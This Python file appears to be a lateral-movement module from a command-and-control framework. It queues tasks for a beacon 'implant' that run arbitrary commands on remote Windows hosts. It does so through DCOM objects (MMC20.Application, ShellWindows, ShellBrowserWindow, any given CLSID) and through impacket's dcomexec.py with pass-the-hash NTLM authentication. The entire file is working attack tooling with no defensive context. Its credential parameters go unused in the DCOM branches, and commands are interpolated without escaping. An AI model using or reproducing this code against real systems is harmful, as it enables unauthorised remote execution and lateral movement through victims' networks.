"""
DCOM Execution — Execute commands via DCOM
"""

import time
from typing import Dict, List, Optional, Any

import sys
import os
sys.path.append(os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__)))))

from core.server import manager, db


class DCOMExec:
    """
    DCOM execution module
    
    Methods:
    - Execute via DCOM (MMC20, ShellWindows, ShellBrowserWindow)
    - Remote DCOM calls
    - Object creation
    """
    
    @staticmethod
    def execute_mmc20(implant_id: str, target: str, command: str,
                      username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Execute via MMC20 Application DCOM
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        if username and password:
            return manager.add_task(
                implant_id,
                f'powershell -command "$d = [Activator]::CreateInstance([Type]::GetTypeFromProgID(\'MMC20.Application\', \'{target}\')); $d.Document.ActiveView.ExecuteShellCommand(\'{command}\', $null, $null, 7)"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'powershell -command "$d = [Activator]::CreateInstance([Type]::GetTypeFromProgID(\'MMC20.Application\', \'{target}\')); $d.Document.ActiveView.ExecuteShellCommand(\'{command}\', $null, $null, 7)"'
            )
    
    @staticmethod
    def execute_shellwindows(implant_id: str, target: str, command: str,
                             username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Execute via ShellWindows DCOM
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        if username and password:
            return manager.add_task(
                implant_id,
                f'powershell -command "$d = [Activator]::CreateInstance([Type]::GetTypeFromCLSID(\'9BA05972-F6A8-11CF-A442-00A0C90A8F39\', \'{target}\')); $d.Item().Document.Application.ShellExecute(\'{command}\', $null, $null, $null, 0)"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'powershell -command "$d = [Activator]::CreateInstance([Type]::GetTypeFromCLSID(\'9BA05972-F6A8-11CF-A442-00A0C90A8F39\', \'{target}\')); $d.Item().Document.Application.ShellExecute(\'{command}\', $null, $null, $null, 0)"'
            )
    
    @staticmethod
    def execute_shellbrowserwindow(implant_id: str, target: str, command: str,
                                   username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Execute via ShellBrowserWindow DCOM
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        if username and password:
            return manager.add_task(
                implant_id,
                f'powershell -command "$d = [Activator]::CreateInstance([Type]::GetTypeFromCLSID(\'C08AFD90-F2A1-11D1-8455-00A0C91F3880\', \'{target}\')); $d.Document.Application.ShellExecute(\'{command}\', $null, $null, $null, 0)"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'powershell -command "$d = [Activator]::CreateInstance([Type]::GetTypeFromCLSID(\'C08AFD90-F2A1-11D1-8455-00A0C91F3880\', \'{target}\')); $d.Document.Application.ShellExecute(\'{command}\', $null, $null, $null, 0)"'
            )
    
    @staticmethod
    def execute_com(implant_id: str, target: str, clsid: str, method: str, command: str,
                    username: Optional[str] = None, password: Optional[str] = None) -> Optional[int]:
        """
        Generic DCOM execution
        
        Args:
            implant_id: Beacon ID
            target: Target system
            clsid: COM class ID
            method: Method to call
            command: Command to execute
            username: Username (optional)
            password: Password (optional)
            
        Returns:
            Task ID or None
        """
        if username and password:
            return manager.add_task(
                implant_id,
                f'powershell -command "$d = [Activator]::CreateInstance([Type]::GetTypeFromCLSID(\'{clsid}\', \'{target}\')); $d.{method}(\'{command}\')"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'powershell -command "$d = [Activator]::CreateInstance([Type]::GetTypeFromCLSID(\'{clsid}\', \'{target}\')); $d.{method}(\'{command}\')"'
            )
    
    @staticmethod
    def execute_impacket(implant_id: str, target: str, command: str,
                         username: str = "Administrator", password: Optional[str] = None,
                         hash_value: Optional[str] = None, domain: str = "") -> Optional[int]:
        """
        Execute using impacket's dcomexec
        
        Args:
            implant_id: Beacon ID
            target: Target system
            command: Command to execute
            username: Username
            password: Password
            hash_value: NTLM hash
            domain: Domain name
            
        Returns:
            Task ID or None
        """
        if hash_value:
            return manager.add_task(
                implant_id,
                f'dcomexec.py {domain}/{username}@{target} -hashes :{hash_value} "{command}"'
            )
        elif password:
            return manager.add_task(
                implant_id,
                f'dcomexec.py {domain}/{username}:{password}@{target} "{command}"'
            )
        else:
            return manager.add_task(
                implant_id,
                f'dcomexec.py {domain}/{username}@{target} "{command}"'
            )
